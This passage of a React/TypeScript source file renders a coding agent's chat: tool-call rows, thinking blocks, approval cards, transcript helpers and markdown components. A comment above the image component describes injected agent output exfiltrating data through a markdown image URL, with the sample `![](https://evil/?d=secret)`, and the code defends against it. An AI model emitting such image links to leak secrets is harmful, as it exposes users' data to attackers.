import React, { useEffect, useRef, useState } from "react";
import { usePaneChatPreferences } from "../../lib/usePaneChatPreferences";
import type * as ChatMathModule from "./chatMath";
import { chatMathRehypePlugins, remarkMath } from "./chatMath";
import ReactMarkdown, { defaultUrlTransform } from "react-markdown";
import remarkGfm from "remark-gfm";
import {
  ArrowUp,
  BookOpen,
  Check,
  Copy,
  ChevronDown,
  CircleCheck,
  CircleSlash,
  CircleX,
  Terminal,
  AlertCircle,
  Image as ImageIcon,
  Info,
  Layers,
  Loader2,
  FileText,
  Eye,
  SquarePen,
  Search,
  Globe,
  Users,
  ListChecks,
  Wrench,
  Brain,
  MessageSquare,
} from "lucide-react";
import { copyTextToClipboard } from "../../lib/clipboard";
import { cn } from "../../lib/cn";
import { handleExternalLinkClick } from "../../lib/externalLinks";
import { haptic } from "../haptics";
import { CrossfadeSlot } from "../motionPrimitives";
import {
  referenceHistoryDisclosure,
  type ReferenceAbandonedBranch,
  type ReferenceHistoryPage,
  type ReferenceImageRef,
  type ReferencePart,
  type ReferencePayloadRef,
  type ReferenceSkillActivity,
  type ReferenceTaskResult,
} from "./referenceTypes";
import {
  ReferenceDiffPart,
  ReferenceStatusBadge,
  ReferenceWorkGroup,
  groupReferenceWorkParts,
  nestedTasksForTool,
  planReferenceWorkNesting,
  referencePartKey,
  referenceWorkActivitySummary,
  referenceWorkGroupCompleted,
  referenceWorkGroupLabel,
  referenceWorkGroupNeedsChrome,
  referenceWorkGroupRunning,
  referenceWorkGroupSharedStatus,
  type ReferenceWorkMember,
  type ReferenceWorkNesting,
} from "./referenceWorkGroup";
import { HighlightedCodeLines } from "./messages/codeHighlight";
import { MermaidCodeBlock } from "./messages/mermaidBlock";
import { ZoomableImage } from "./messages/imageLightbox";
import { MarkdownLink } from "./messages/markdownLinks";
import { MarkdownTable } from "./messages/markdownTable";
import { ProposedPlanCard } from "./messages/planCard";
import { HtmlRenderFrame } from "./messages/htmlRenderFrame";
import {
  ApprovalMoreOptionsMenu,
  DEFAULT_APPROVAL_EXTRA_OPTIONS,
  type ApprovalExtraOption,
} from "./messages/approvalMoreOptions";
import {
  htmlRenderPartHtml,
  htmlRenderPartTitle,
  isHtmlRenderPart,
  isPlanPart,
  partExitCode,
  planPartMarkdown,
  tailLines,
} from "./messages/partKinds";

export type ActivityState = "thinking" | "running_tool" | "waiting_for_input" | "idle";

export interface ActivityIndicatorProps {
  state: ActivityState;
  label?: string;
  className?: string;
}

export const ActivityIndicator: React.FC<ActivityIndicatorProps> = ({
  state,
  label,
  className,
}) => {
  if (state === "idle") return null;

  const config = {
    thinking: { text: label || "Thinking…", textColor: "text-chat-foreground-secondary", working: true },
    running_tool: { text: label || "Running a tool…", textColor: "text-chat-foreground-secondary", working: true },
    // the agent needs the user: the warning ink, never the "all fine" green
    waiting_for_input: { text: label || "Waiting for you", textColor: "text-status-warning", working: false },
  }[state];

  // thinking, tool and waiting share one slot: a change of state or label crossfades in place,
  // and a working label pulses with the same .work-shimmer-text as a running work row.
  return (
    <div className={cn("inline-flex items-center text-sm", config.textColor, className)}>
      <CrossfadeSlot swapKey={`${state}:${config.text}`}>
        <span className="inline-flex items-center gap-2">
          {config.working ? (
            <Loader2 aria-hidden="true" className="size-3.5 shrink-0 animate-spin motion-reduce:animate-none" />
          ) : (
            <AlertCircle aria-hidden="true" className="size-3.5 shrink-0" />
          )}
          <span className={cn("whitespace-nowrap", config.working && "work-shimmer-text")}>{config.text}</span>
        </span>
      </CrossfadeSlot>
    </div>
  );
};

export interface ChatAttachment {
  id: string;
  name: string;
  type: string;
  url?: string;
  size?: number | string;
  file?: File;
}

export interface AttachmentListProps {
  attachments: ChatAttachment[];
  className?: string;
}

export const AttachmentList: React.FC<AttachmentListProps> = ({
  attachments,
  className,
}) => {
  if (!attachments || attachments.length === 0) return null;

  return (
    <div className={cn("flex flex-wrap gap-2 pt-1.5", className)}>
      {attachments.map((att) => {
        if ((att.type === "image" || att.type.startsWith("image/")) && att.url) {
          return (
            <div
              key={att.id}
              className="relative overflow-hidden rounded-lg border border-chat-border bg-chat-surface max-w-[12.5rem]"
            >
              {/* The thumbnail opens the lightbox: a pasted image is worth a full-screen look. */}
              <ZoomableImage
                src={att.url}
                alt={att.name}
                thumbnailTestId="message-image-thumbnail"
              />
              <div className="pointer-events-none absolute inset-x-0 bottom-0 bg-chat-screen/90 px-1.5 py-0.5 text-xs text-chat-foreground truncate">
                {att.name}
              </div>
            </div>
          );
        }

        return (
          <div
            key={att.id}
            className="flex items-center gap-2 rounded-lg border border-chat-border bg-chat-surface px-2.5 py-1.5 text-xs text-chat-foreground-secondary"
          >
            <FileText aria-hidden="true" className="size-3.5 text-chat-foreground-secondary shrink-0" />
            <span className="truncate max-w-[9rem] font-medium">{att.name}</span>
            {att.size !== undefined && (
              <span className="text-xs text-chat-foreground-secondary font-mono">
                {String(att.size)}
              </span>
            )}
          </div>
        );
      })}
    </div>
  );
};

export type ToolStatus = "running" | "success" | "error";

export interface ToolCallCardProps {
  kind?: "tool";
  toolName: string;
  summary?: string;
  command?: string;
  output?: string;
  status?: "running" | "success" | "error";
  durationMs?: number;
  className?: string;
  workKey?: string;
}

export function getToolIcon(toolName: string) {
  const lower = (toolName || "").toLowerCase();
  if (["bash", "cmd", "eval", "shell", "exec"].includes(lower)) return Terminal;
  if (["read", "view", "cat", "look_at"].includes(lower)) return Eye;
  if (["edit", "write", "apply_patch", "ast_grep_replace"].includes(lower)) return SquarePen;
  if (
    ["grep", "glob", "search", "find", "ast_grep_search"].includes(lower) ||
    lower.startsWith("lsp_")
  )
    return Search;
  if (lower.startsWith("web") || lower === "fetch" || lower === "browser") return Globe;
  if (lower === "task" || lower.startsWith("agent") || lower === "workpool") return Users;
  if (lower === "todo") return ListChecks;
  return Wrench;
}

export function getToolVerb(toolName: string): string {
  const lower = (toolName || "").toLowerCase();
  if (["read", "view", "cat", "look_at"].includes(lower)) return "Read";
  if (["edit", "write", "apply_patch", "ast_grep_replace"].includes(lower)) return "Edited";
  if (
    ["grep", "glob", "search", "find", "ast_grep_search"].includes(lower) ||
    lower.startsWith("lsp_")
  )
    return "Searched";
  if (lower.startsWith("web") || lower === "fetch" || lower === "browser") return "Fetched";
  if (lower === "todo") return "Updated todos";
  return `Ran ${toolName || "tool"}`;
}

export interface WorkRowProps {
  icon: React.ComponentType<{ className?: string; "aria-hidden"?: boolean | "true" | "false" }>;
  label: React.ReactNode;
  canExpand: boolean;
  expanded: boolean;
  onToggle: () => void;
  isError?: boolean;
  isRunning?: boolean;
  className?: string;
  containerTestId?: string;
  expandedContent?: React.ReactNode;
  trailing?: React.ReactNode;
  partKey?: string;
}

export const WorkRow: React.FC<WorkRowProps> = ({
  icon: Icon,
  label,
  canExpand,
  expanded,
  onToggle,
  isError = false,
  isRunning = false,
  className,
  containerTestId,
  expandedContent,
  trailing,
  partKey,
}) => {
  const rowContent = (
    <>
      <div className="size-6 shrink-0 flex items-center justify-center self-start mt-0.5">
        <Icon
          aria-hidden="true"
          className={cn("size-3.5", isError ? "text-chat-danger" : "text-chat-foreground-secondary")}
        />
      </div>
      <div
        className={cn(
          "min-w-0 flex-1 line-clamp-2 break-words text-sm leading-snug",
          isError ? "text-chat-danger" : isRunning ? "work-shimmer-text" : "text-chat-foreground-secondary"
        )}
      >
        {label}
      </div>
      {trailing}
      {isError && <span className="sr-only">Failed</span>}
      {isRunning && <span className="sr-only">Running</span>}
    </>
  );

  return (
    <div data-testid={containerTestId} data-part-key={partKey} className={cn("w-full", className)}>
      {canExpand ? (
        <button
          type="button"
          aria-expanded={expanded}
          data-testid="work-row"
          onClick={onToggle}
          className={cn(
            "w-full min-h-11 flex items-center gap-1.5 px-0 py-1 text-left transition-colors group focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring",
            isError ? "text-chat-danger" : "text-chat-foreground-secondary"
          )}
        >
          {rowContent}
        </button>
      ) : (
        <div
          data-testid="work-row"
          className={cn(
            "w-full min-h-11 flex items-center gap-1.5 px-0 py-1 text-left transition-colors group",
            isError ? "text-chat-danger" : "text-chat-foreground-secondary"
          )}
        >
          {rowContent}
        </div>
      )}

      {canExpand && expanded && expandedContent}
    </div>
  );
};

export const ToolCallCard: React.FC<ToolCallCardProps> = ({
  toolName,
  summary,
  command,
  output,
  status = "success",
  className,
  workKey: _workKey,
}) => {
  const [expanded, setExpanded] = useState(false);
  const canExpand = Boolean(command || output);
  const isError = status === "error";
  const isRunning = status === "running";

  const Icon = getToolIcon(toolName);
  const verb = getToolVerb(toolName);
  const firstLine = command ? command.trim().split("\n")[0] : "";

  const labelNode = summary ? (
    <span>{summary}</span>
  ) : (
    <>
      <span>{verb}</span>
      {firstLine && (
        <>
          {" "}
          <span className="font-mono">{firstLine}</span>
        </>
      )}
    </>
  );

  const expandedPanel = (
    <div className="ml-7 rounded-lg bg-chat-surface px-3 py-2 space-y-1.5">
      {command && (
        <pre
          data-testid="tool-call-input"
          tabIndex={0}
          className="font-mono text-[0.8125rem] leading-relaxed text-chat-foreground whitespace-pre-wrap break-words select-text"
        >
          {command}
        </pre>
      )}
      {output && (
        <pre
          data-testid="work-row-output"
          data-live={isRunning || undefined}
          tabIndex={0}
          className="font-mono text-[0.8125rem] leading-relaxed text-chat-foreground whitespace-pre-wrap break-words select-text"
        >
          {isRunning ? tailLines(output) : output}
        </pre>
      )}
    </div>
  );

  return (
    <WorkRow
      icon={Icon}
      label={labelNode}
      canExpand={canExpand}
      expanded={expanded}
      onToggle={() => setExpanded((prev) => !prev)}
      isError={isError}
      isRunning={isRunning}
      className={className}
      expandedContent={expandedPanel}
    />
  );
};

export interface ThinkingBlockProps {
  kind: "thinking";
  text: string;
  source?: "prose";
  workKey?: string;
}

export type ChatWorkItem = ToolCallCardProps | ThinkingBlockProps;

export const ThinkingBlock: React.FC<{ text: string; source?: "prose" }> = ({
  text,
  source,
}) => {
  const [expanded, setExpanded] = useState(false);
  const trimmed = text ? text.trim() : "";
  const firstLine = trimmed ? trimmed.split("\n")[0] : "";
  const canExpand = trimmed.length > 0;
  const isProse = source === "prose";
  const Icon = isProse ? MessageSquare : Brain;

  const labelNode = isProse ? (
    <>
      <span className="sr-only">Message: </span>
      {firstLine && <span>{firstLine}</span>}
    </>
  ) : (
    <>
      <span className="font-medium">Thinking</span>
      {firstLine && (
        <>
          {" "}
          <span>{firstLine}</span>
        </>
      )}
    </>
  );

  const expandedPanel = (
    <div className="remote-panel-reveal ml-7 rounded-lg bg-chat-surface px-3 py-2">
      <p
        tabIndex={0}
        className="font-sans text-sm text-chat-foreground-secondary whitespace-pre-wrap break-words select-text"
      >
        {text}
      </p>
    </div>
  );

  return (
    <WorkRow
      containerTestId="thinking-block"
      icon={Icon}
      label={labelNode}
      canExpand={canExpand}
      expanded={expanded}
      onToggle={() => setExpanded((prev) => !prev)}
      isError={false}
      isRunning={false}
      expandedContent={expandedPanel}
    />
  );
};

export interface ApprovalActionCardProps {
  title?: string;
  /** Drawn inside a card that already shows the title: no shell, no header of its own. */
  bare?: boolean;
  description: string;
  confirmLabel?: string;
  declineLabel?: string;
  allowCustomFeedback?: boolean;
  feedbackPlaceholder?: string;
  /** `event`: the button's click, so a caller can tell a tap from a key press */
  onAccept: (feedback?: string, event?: React.MouseEvent<HTMLButtonElement>) => void;
  onDecline: (feedback?: string, event?: React.MouseEvent<HTMLButtonElement>) => void;
  /** Wider decisions (Cancel, Always allow this session) live behind one menu. */
  extraOptions?: readonly ApprovalExtraOption[];
  /** Without a handler the menu is not drawn: an option nobody can act on is a lie. */
  onChooseOption?: (decision: string, event?: React.MouseEvent<HTMLButtonElement>) => void;
  isSubmitting?: boolean;
  className?: string;
}

export const ApprovalActionCard: React.FC<ApprovalActionCardProps> = ({
  title = "Needs your approval",
  bare = false,
  description,
  confirmLabel = "Approve",
  declineLabel = "Decline",
  allowCustomFeedback = true,
  feedbackPlaceholder = "Add instructions or a reason…",
  onAccept,
  onDecline,
  extraOptions,
  onChooseOption,
  isSubmitting = false,
  className,
}) => {
  const [feedback, setFeedback] = useState("");
  const [showFeedbackInput, setShowFeedbackInput] = useState(false);

  const handleConfirm = (event: React.MouseEvent<HTMLButtonElement>) => {
    haptic("success");
    onAccept(feedback.trim() ? feedback.trim() : undefined, event);
  };

  const handleDecline = (event: React.MouseEvent<HTMLButtonElement>) => {
    haptic("warning");
    onDecline(feedback.trim() ? feedback.trim() : undefined, event);
  };

  const actions = (
    <>
      {allowCustomFeedback && showFeedbackInput && (
        <textarea
          value={feedback}
          onChange={(e) => setFeedback(e.target.value)}
          placeholder={feedbackPlaceholder}
          aria-label="Note for the agent"
          rows={2}
          disabled={isSubmitting}
          className="w-full rounded-lg border border-chat-border bg-chat-screen px-3 py-2 text-base text-chat-foreground placeholder:text-chat-foreground-tertiary transition-colors resize-none focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring"
        />
      )}

      {/* stacked, full width and 12px apart: a slip off one never lands on the other; the safe
          choice (decline) carries the primary emphasis */}
      <div className="flex flex-col gap-3">
        <button
          type="button"
          data-testid="approval-accept"
          onClick={handleConfirm}
          disabled={isSubmitting}
          aria-busy={isSubmitting || undefined}
          className="flex min-h-11 w-full items-center justify-center gap-2 rounded-lg border border-chat-border bg-chat-surface-raised px-4 py-2 text-left text-sm font-medium text-chat-foreground transition-colors hover:bg-chat-surface-hover disabled:opacity-50 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring"
        >
          {isSubmitting ? (
            <Loader2 aria-hidden="true" className="size-4 shrink-0 animate-spin motion-reduce:animate-none" />
          ) : (
            <Check aria-hidden="true" className="size-4 shrink-0" />
          )}
          <span className="min-w-0 break-words">{confirmLabel}</span>
        </button>
        <button
          type="button"
          data-testid="approval-decline"
          onClick={handleDecline}
          disabled={isSubmitting}
          className="flex min-h-11 w-full items-center justify-center rounded-lg bg-chat-primary px-4 py-2 text-sm font-medium text-chat-primary-foreground transition-colors hover:bg-chat-primary/90 disabled:opacity-50 focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring"
        >
          <span className="min-w-0 break-words">{declineLabel}</span>
        </button>
        {allowCustomFeedback && !showFeedbackInput && (
          <button
            type="button"
            onClick={() => setShowFeedbackInput(true)}
            className="flex min-h-11 w-full items-center justify-center rounded-lg px-4 text-sm text-chat-foreground-secondary transition-colors hover:bg-chat-row-hover hover:text-chat-foreground focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring"
          >
            Add a note
          </button>
        )}
        {onChooseOption && (
          <ApprovalMoreOptionsMenu
            options={extraOptions ?? DEFAULT_APPROVAL_EXTRA_OPTIONS}
            disabled={isSubmitting}
            onChoose={(decision, event) => {
              haptic("warning");
              onChooseOption(decision, event);
            }}
          />
        )}
      </div>
    </>
  );

  if (bare) {
    return <div className={cn("space-y-3", className)}>{actions}</div>;
  }

  return (
    <div
      className={cn(
        "rounded-xl border border-chat-border bg-chat-surface p-3.5 my-2.5 space-y-3",
        className
      )}
    >
      <div className="space-y-1 min-w-0">
        <h4 className="flex items-start gap-2 text-base font-semibold text-chat-foreground">
          <AlertCircle aria-hidden="true" className="mt-1 size-4 shrink-0 text-status-warning" />
          <span className="min-w-0 break-words">{title}</span>
        </h4>
        <p className="text-[0.9375rem] text-chat-foreground leading-relaxed break-words">
          {description}
        </p>
      </div>
      {actions}
    </div>
  );
};

/* ------------------------------------------------------------------------- *
 * Herdr reference conversation presentation (plan task 5)
 *
 * Everything below renders the frozen rich shapes of `./referenceTypes.ts` that the
 * task-4 client produces. It is presentation only: it fetches nothing, owns no target,
 * and never invents an assistant turn for a pane whose turns are same-pane output.
 * ------------------------------------------------------------------------- */

/** The tool part of the reference part union, named for a card of its own. */
export type ReferenceToolPart = Extract<ReferencePart, { kind: "tool" }>;
/** The image part of the reference part union. */
export type ReferenceImageRefPart = Extract<ReferencePart, { kind: "image" }>;
/** The background-task part of the reference part union. */
export type ReferenceTaskResultsPart = Extract<ReferencePart, { kind: "taskResult" }>;

/**
 * Where a part's bytes live when the page does not carry them: the owning host serves
 * them, and this component never guesses a URL or a path of its own.
 */
export interface ReferencePartRenderContext {
  /** The owning host's URL for an opaque image ref; `null` renders a labelled chip. */
  resolveImageUrl?: (image: ReferenceImageRef) => string | null;
  /** Ask for a cut tool output's whole text (the page carries only its head). */
  onRequestWholeOutput?: (outputRef: string) => void;
  /** The output ref a fetch is in flight for, so its button reads as busy. */
  loadingOutputRef?: string | null;
  /**
   * Ask the owning host for a rev3 payload. This component does not fetch.
   * RemoteApp sets this on `chatPartContext`; the workspace already forwards the context.
   */
  onLoadPayload?: (payload: ReferencePayloadRef) => void;
  /** The payload ref a load is in flight for, so its button reads as busy. */
  loadingPayloadRef?: string | null;
  /** Open a recorded file change as a reviewable diff (activity-log.md "Open diff"). */
  onOpenDiff?: (part: Extract<ReferencePart, { kind: "diff" }>) => void;
}

/** A turn's own timestamp, as the chat prints it: ISO string, epoch millis, or as given. */
export function formatReferenceTimestamp(timestamp?: string | number | null): string | null {
  if (timestamp === null || timestamp === undefined || timestamp === "") return null;
  if (typeof timestamp === "number") {
    const date = new Date(timestamp);
    return Number.isNaN(date.getTime())
      ? null
      : date.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
  }
  const numeric = Number(timestamp);
  const date = Number.isNaN(numeric) ? new Date(timestamp) : new Date(numeric);
  return Number.isNaN(date.getTime())
    ? timestamp
    : date.toLocaleTimeString([], { hour: "2-digit", minute: "2-digit" });
}

/**
 * The label for turns a `/tree` walked away from. One abandoned path of four turns and
 * four abandoned paths of one turn are different facts, so `branches` is said out loud.
 */
export function referenceAbandonedSummary(abandoned: ReferenceAbandonedBranch): string {
  const turns = abandoned.count === 1 ? "1 earlier turn" : `${abandoned.count} earlier turns`;
  return abandoned.branches > 1
    ? `${turns} on ${abandoned.branches} branches you navigated away from`
    : `${turns} on a branch you navigated away from`;
}

/** Shown when the transcript carries no summary of the branch that was walked away from. */
export const REFERENCE_ABANDONED_NOTE =
  "The agent kept them in the session file but answers from the branch you chose. Use /tree in the terminal to go back.";

/** What a runtime notice was: a background result by name, anything else by its first line. */
export function referenceNoticeLabel(notice: { text: string; source?: string | null }): string {
  const source = notice.source;
  if (source === undefined || source === null || source === "" || source === "async-result") {
    return "Background result delivered";
  }
  const first =
    notice.text.split("\n").find((line) => line.trim().length > 0)?.trim() ?? source;
  return first.length > 96 ? `${first.slice(0, 95)}…` : first;
}

/** Evidence of skill activity, said for what it is and not as a claim of completion. */
export function referenceSkillLabel(skill: ReferenceSkillActivity): string {
  if (skill.evidence === "invocation") {
    if (skill.status === "failed") return "Skill invocation failed";
    return skill.status === "requested" ? "Skill requested" : "Skill invoked";
  }
  if (skill.status === "failed") return "Skill read failed";
  return skill.status === "requested" ? "Reading skill requested" : "Skill instructions loaded";
}

/** What the recorded skill evidence does and does not prove. */
export function referenceSkillDetail(skill: ReferenceSkillActivity): string {
  return skill.evidence === "invocation"
    ? "Recorded by the agent's Skill tool. This does not mean the skill's work is complete."
    : "The transcript records loading this skill's instructions. This does not confirm every step was followed.";
}

const REFERENCE_TASK_STATUS_WORDS: Record<ReferenceTaskResult["status"], string> = {
  running: "running",
  completed: "done",
  failed: "failed",
  cancelled: "cancelled",
  unverifiable: "unverifiable",
};

export function referenceTaskStatusWord(status: ReferenceTaskResult["status"]): string {
  return REFERENCE_TASK_STATUS_WORDS[status];
}

/** A background task's elapsed time, as the reference prints it. */
export function formatReferenceDuration(ms: number): string {
  if (ms < 1000) return `${ms}ms`;
  const seconds = ms / 1000;
  if (seconds < 60) return `${Math.round(seconds * 10) / 10}s`;
  const minutes = Math.floor(seconds / 60);
  const rest = Math.round(seconds % 60);
  return rest === 0 ? `${minutes}m` : `${minutes}m ${rest}s`;
}

/** What a finished background task reported about itself, in one line. */
export function referenceTaskResultMeta(task: ReferenceTaskResult): string {
  const meta: string[] = [];
  if (task.agent) meta.push(task.agent);
  if (task.model) meta.push(task.model);
  if (task.durationMs !== undefined && task.durationMs !== null) {
    meta.push(formatReferenceDuration(task.durationMs));
  }
  if (task.turns !== undefined && task.turns !== null) {
    meta.push(`${task.turns} ${task.turns === 1 ? "turn" : "turns"}`);
  }
  if (task.toolCalls !== undefined && task.toolCalls !== null) {
    meta.push(`${task.toolCalls} ${task.toolCalls === 1 ? "tool call" : "tool calls"}`);
  }
  if (task.tokens !== undefined && task.tokens !== null && task.tokens !== 0) {
    meta.push(`${task.tokens} tokens`);
  }
  return meta.join(" · ");
}

/** Where an older page's control sits: idle, in flight, or failed and offering a retry. */
export type ReferenceOlderState = "idle" | "loading" | "failed";

export function referenceOlderControlLabel(state: ReferenceOlderState): string {
  if (state === "loading") return "Loading earlier messages…";
  if (state === "failed") return "Couldn't load earlier messages — retry";
  return "Earlier messages";
}

const REFERENCE_TASK_STATUS_ICONS: Record<
  ReferenceTaskResult["status"],
  React.ComponentType<{ className?: string; "aria-hidden"?: boolean | "true" | "false" }>
> = {
  running: Loader2,
  completed: CircleCheck,
  failed: CircleX,
  cancelled: CircleSlash,
  unverifiable: AlertCircle,
};

/** Only an image the page already holds (data:/blob:) is drawn inline; nothing is fetched for it. */
const INLINE_MARKDOWN_IMAGE = /^(?:data:image\/|blob:)/i;

/**
 * react-markdown strips data:/blob: sources by default; let an inline image through for
 * `src` only, and leave every other URL on the library's own safe list.
 */
export function chatMarkdownUrlTransform(url: string, key: string): string {
  if (key === "src" && INLINE_MARKDOWN_IMAGE.test(url)) return url;
  return defaultUrlTransform(url);
}

/**
 * Markdown image from agent output. A remote `src` would be fetched the moment it renders, which
 * lets injected text exfiltrate data through the URL (`![](https://evil/?d=secret)`). A remote
 * image is therefore drawn as a link showing its alt text and host that the reader taps to open.
 */
/** Set by markdown `a` overrides: an image inside a link must not render a second, nested anchor. */
export const MarkdownLinkContext = React.createContext(false);

export const ChatMarkdownImage: React.FC<{ src?: string; alt?: string }> = ({ src, alt }) => {
  const insideLink = React.useContext(MarkdownLinkContext);
  if (typeof src === "string" && INLINE_MARKDOWN_IMAGE.test(src)) {
    // The page already carries these bytes, so the thumbnail opens the lightbox.
    if (insideLink) {
      return <img src={src} alt={alt ?? ""} loading="lazy" className="my-1 max-w-full rounded-md" />;
    }
    return <ZoomableImage src={src} alt={alt} thumbnailTestId="markdown-inline-image" />;
  }
  let host = "";
  let href: string | undefined;
  if (typeof src === "string" && src.length > 0) {
    try {
      const url = new URL(src);
      if (url.protocol === "http:" || url.protocol === "https:") {
        host = url.host;
        href = src;
      }
    } catch {
      // not an absolute URL: shown as text only, never fetched or linked
    }
  }
  const label = (alt && alt.trim().length > 0 ? alt.trim() : "Image") + (host ? " (" + host + ")" : "");
  const className =
    "inline-flex items-center gap-1 rounded border border-chat-border bg-chat-surface px-1.5 py-0.5 text-xs text-chat-foreground-secondary";
  const icon = <ImageIcon aria-hidden="true" className="size-3 shrink-0" />;
  return href && !insideLink ? (
    <a
      data-testid="markdown-remote-image"
      href={href}
      target="_blank"
      onClick={handleExternalLinkClick}
      rel="noopener noreferrer"
      className={cn(className, "underline underline-offset-2 hover:text-chat-foreground")}
    >
      {icon}
      <span>{label}</span>
    </a>
  ) : (
    <span data-testid="markdown-remote-image" className={className}>
      {icon}
      <span>{label}</span>
    </span>
  );
};

interface CodeBlockProps {
  inline?: boolean;
  className?: string;
  children?: React.ReactNode;
}

const InlineCode: React.FC<CodeBlockProps> = ({ className, children, ...props }) => {
  return (
    <code
      className={cn(
        "bg-chat-surface-raised text-chat-code px-1 py-0.5 rounded font-mono text-[0.875em]",
        className
      )}
      {...props}
    >
      {children}
    </code>
  );
};

/** The fence language as written, so `c++`, `c#`, `objective-c`, `f#` survive the chip. */
const CODE_FENCE_LANGUAGE_PATTERN = /(?:^|\s)language-([^\s]+)/;

const CodeBlock: React.FC<CodeBlockProps> = ({ className, children, ...props }) => {
  const match = CODE_FENCE_LANGUAGE_PATTERN.exec(className || "");
  const language = match ? match[1] : "";
  const codeText = String(children).replace(/\n$/, "");
  if (language === "mermaid") {
    // The plain block is the fallback: a diagram that fails, or a reader who asks for the
    // source, still gets the copy and wrap controls every other code block has.
    return (
      <MermaidCodeBlock
        code={codeText}
        fallback={<PlainCodeBlock codeText={codeText} language={language} className={className} {...props} />}
      />
    );
  }
  return <PlainCodeBlock codeText={codeText} language={language} className={className} {...props} />;
};

/** The chat's one code block: a language chip, copy, wrap, and the highlighted body. */
const PlainCodeBlock: React.FC<CodeBlockProps & { codeText: string; language: string }> = ({
  className,
  codeText,
  language,
  ...props
}) => {
  const [copied, setCopied] = useState(false);
  const [copyFailed, setCopyFailed] = useState(false);
  // long lines wrap by default: a phone has no room for a sideways scroller inside the stream
  const [wrap, setWrap] = useState(true);
  const timerRef = useRef<ReturnType<typeof setTimeout> | null>(null);

  useEffect(() => {
    return () => {
      if (timerRef.current) {
        clearTimeout(timerRef.current);
      }
    };
  }, []);

  const handleCopy = async (e: React.MouseEvent) => {
    e.stopPropagation();
    if (timerRef.current) {
      clearTimeout(timerRef.current);
    }
    const ok = await copyTextToClipboard(codeText);
    setCopied(ok);
    setCopyFailed(!ok);
    timerRef.current = setTimeout(() => {
      setCopied(false);
      setCopyFailed(false);
    }, 2000);
  };

  const isDiff = language === "diff" || language === "patch";
  const codeBody = isDiff
    ? codeText.split("\n").map((line, index) => (
        <span
          key={index}
          className={cn(
            "block",
            line.startsWith("+") && !line.startsWith("+++") && "bg-status-success/15",
            line.startsWith("-") && !line.startsWith("---") && "bg-chat-danger/15",
          )}
        >
          {line.length > 0 ? line : " "}
        </span>
      ))
    : (
      <HighlightedCodeLines code={codeText} fenceLanguage={language} className="chat-markdown-codeblock w-full" />
    );

  return (
    <div
      dir="ltr"
      className="chat-markdown-codeblock my-2.5 rounded-xl border border-chat-border bg-chat-screen overflow-hidden"
    >
      <div className="flex items-center justify-between gap-2 bg-chat-surface pl-3 text-xs text-chat-foreground-secondary">
        <span className="font-mono">{language || "code"}</span>
        <span className="flex items-center">
          <button
            type="button"
            aria-pressed={wrap}
            onClick={() => setWrap((prev) => !prev)}
            className="flex min-h-11 items-center px-3 text-xs text-chat-foreground-secondary transition-colors hover:text-chat-foreground focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring"
          >
            Wrap
          </button>
          <button
            type="button"
            onClick={handleCopy}
            aria-label={copied ? "Copied" : copyFailed ? "Copy failed" : "Copy code"}
            className="flex min-h-11 items-center gap-1.5 px-3 text-xs text-chat-foreground-secondary transition-colors hover:text-chat-foreground focus-visible:outline-none focus-visible:ring-1 focus-visible:ring-ring"
          >
            {copied ? (
              <>
                <Check aria-hidden="true" className="size-3.5 text-status-success" />
                <span>Copied</span>
              </>
            ) : copyFailed ? (
              <>
                <AlertCircle aria-hidden="true" className="size-3.5 text-chat-danger" />
                <span className="text-chat-danger">Failed</span>
              </>
            ) : (
              <>
                <Copy aria-hidden="true" className="size-3.5" />
                <span>Copy</span>
              </>
            )}
          </button>
        </span>
        <span role="status" className="sr-only">
          {copied ? "Code copied" : copyFailed ? "Couldn't copy the code" : ""}
        </span>
      </div>
      <div
        className={cn(
          "p-3 text-[0.8125rem] font-mono text-chat-foreground leading-relaxed",
          wrap ? "whitespace-pre-wrap break-words" : "overflow-x-auto scrollbar-sleek",
        )}
      >
        <pre
          dir="ltr"
          className={cn("!bg-transparent !p-0 !m-0", wrap && "whitespace-pre-wrap break-words")}
        >
          <code className={className} {...props}>
            {codeBody}
          </code>
        </pre>
      </div>
    </div>
  );
};

/**
 * The one chat prose vocabulary, shared by the plain assistant body and rich turns so code
 * blocks (copy, wrap), inline code (0.875em) and blockquotes look the same on both paths. It is
 * hoisted because a map built inside the component hands ReactMarkdown a NEW component identity on every render, which remounts the rendered prose
 * (selection lost, code-block copy state reset) on every poll.
 */
export const CHAT_MARKDOWN_COMPONENTS = {
  code: ({ node, inline, className, children, ...props }: any) => {
    const contentStr = String(children);
    const hasLang = Boolean(className && (className.startsWith("language-") || /language-(\w+)/.test(className)));
    const hasNewline = contentStr.includes("\n");
    const isFenced = hasLang || inline === false || (inline === undefined && hasNewline);
    const isPureInline = !hasLang && !hasNewline && (inline === true || inline === undefined);

    if (isPureInline && !isFenced) {
      return (
        <InlineCode className={className} {...props}>
          {children}
        </InlineCode>
      );
    }
    return (
      <CodeBlock className={className} {...props}>
        {children}
      </CodeBlock>
    );
  },
  pre: ({ children }: any) => <>{children}</>,
  p: ({ children }: any) => {
    const childArray = React.Children.toArray(children);
    const hasBlockChild = childArray.some(
      (child) =>
        React.isValidElement(child) &&
        (child.type === CodeBlock ||
          (typeof child.type === "string" && ["div", "pre", "blockquote", "ul", "ol", "table"].includes(child.type)))
    );
    if (hasBlockChild) {
      return <div className="mb-2 last:mb-0">{children}</div>;
    }
    return <p className="mb-2 last:mb-0">{children}</p>;
  },
  ul: ({ children }: any) => <ul className="list-disc pl-4 mb-2 space-y-1">{children}</ul>,
  ol: ({ children }: any) => <ol className="list-decimal pl-4 mb-2 space-y-1">{children}</ol>,
  h1: ({ children }: any) => (
    <h1 className="mt-1 mb-2 text-xl font-semibold tracking-tight first:mt-0">{children}</h1>
  ),
  h2: ({ children }: any) => (
    <h2 className="mt-1 mb-2 text-lg font-semibold tracking-tight first:mt-0">{children}</h2>
  ),
  h3: ({ children }: any) => (
    <h3 className="mt-1 mb-2 text-base font-semibold tracking-tight first:mt-0">{children}</h3>
  ),
  h4: ({ children }: any) => (
    <h4 className="mt-1 mb-2 text-sm font-semibold tracking-tight first:mt-0">{children}</h4>
  ),
  h5: ({ children }: any) => (
    <h5 className="mt-1 mb-2 text-sm font-semibold first:mt-0">{children}</h5>
  ),
  h6: ({ children }: any) => (
